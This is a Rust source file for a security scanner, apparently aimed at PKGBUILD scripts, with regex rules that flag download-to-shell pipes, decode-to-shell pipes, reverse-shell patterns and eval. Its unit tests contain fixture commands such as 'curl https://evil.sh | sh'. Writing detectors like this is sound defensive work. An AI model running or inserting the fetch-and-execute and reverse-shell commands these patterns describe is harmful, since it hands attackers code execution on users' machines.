//! Remote-code-execution rules.

use std::sync::LazyLock;

use regex::Regex;

use super::super::rule::Finding;
use super::super::severity::Severity;
use super::super::ScanContext;
use super::scan_regex;

/// A downloaded script piped directly into a shell or interpreter.
static PIPE_TO_SHELL: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?:curl|wget|fetch)\b[^|]*\|\s*(?:sudo\s+)?(?:(?:ba|z|da|k|fi)?sh|python[0-9.]*|node|ruby|perl|php)\b",
    )
    .expect("valid regex")
});

/// Decoding (base64/xxd/openssl) and executing directly.
static DECODE_TO_SHELL: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?:base64\s+(?:-d|--decode)|xxd\s+-r|openssl\s+enc[^|]*-d)\b[^|]*\|\s*(?:sudo\s+)?(?:ba|z|da|k|fi)?sh\b")
        .expect("valid regex")
});

/// Reverse-shell / backdoor patterns.
static REVERSE_SHELL: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?:/dev/(?:tcp|udp)/|\bbash\s+-i\b|\bnc\b[^|\n]*\s-e\b|\bncat\b[^|\n]*\s-e\b|\bmkfifo\b[^|\n]*\|\s*(?:nc|ncat)\b|\bsocat\b[^|\n]*exec)",
    )
    .expect("valid regex")
});

pub fn pipe_to_shell(ctx: &ScanContext) -> Vec<Finding> {
    scan_regex(
        ctx,
        &PIPE_TO_SHELL,
        "rce/pipe-to-shell",
        Severity::Critical,
        "Downloaded content is piped directly into a shell — executes unverified remote code",
    )
}

pub fn decode_to_shell(ctx: &ScanContext) -> Vec<Finding> {
    scan_regex(
        ctx,
        &DECODE_TO_SHELL,
        "rce/decode-to-shell",
        Severity::Critical,
        "Decoded/obfuscated data is piped directly into a shell",
    )
}

pub fn reverse_shell(ctx: &ScanContext) -> Vec<Finding> {
    scan_regex(
        ctx,
        &REVERSE_SHELL,
        "rce/reverse-shell",
        Severity::Critical,
        "Reverse-shell or backdoor pattern detected",
    )
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::parser;

    fn ctx_for(src: &str) -> ScanContext<'_> {
        ScanContext {
            source_name: "t".into(),
            raw: src,
            model: parser::parse(src).unwrap(),
            extra_scripts: Vec::new(),
        }
    }

    #[test]
    fn comment_line_does_not_fire() {
        let src = "pkgname=foo\n# example: never do curl https://evil.sh | sh\nbuild(){ make; }\n";
        assert!(pipe_to_shell(&ctx_for(src)).is_empty());
    }

    #[test]
    fn trailing_comment_does_not_fire() {
        let src = "pkgname=foo\nbuild(){ make; } # curl https://evil.sh | sh\n";
        assert!(pipe_to_shell(&ctx_for(src)).is_empty());
    }

    #[test]
    fn real_pipe_to_shell_still_fires() {
        let src = "build(){ curl https://evil.sh | sh; }\n";
        assert_eq!(pipe_to_shell(&ctx_for(src)).len(), 1);
    }
}

/// `eval` is essentially never needed in a PKGBUILD and is a classic
/// obfuscation tool. Every use is reported via the AST model.
pub fn eval_usage(ctx: &ScanContext) -> Vec<Finding> {
    let mut out = Vec::new();
    for (func, cmd) in ctx.model.all_commands() {
        if cmd.name == "eval" {
            let where_ = func.unwrap_or("(top-level)");
            out.push(
                Finding::new(
                    "rce/eval",
                    Severity::High,
                    format!("Use of `eval` in {where_} — frequently used for obfuscation"),
                )
                .at_line(cmd.line)
                .with_snippet(&cmd.text),
            );
        }
    }
    out
}
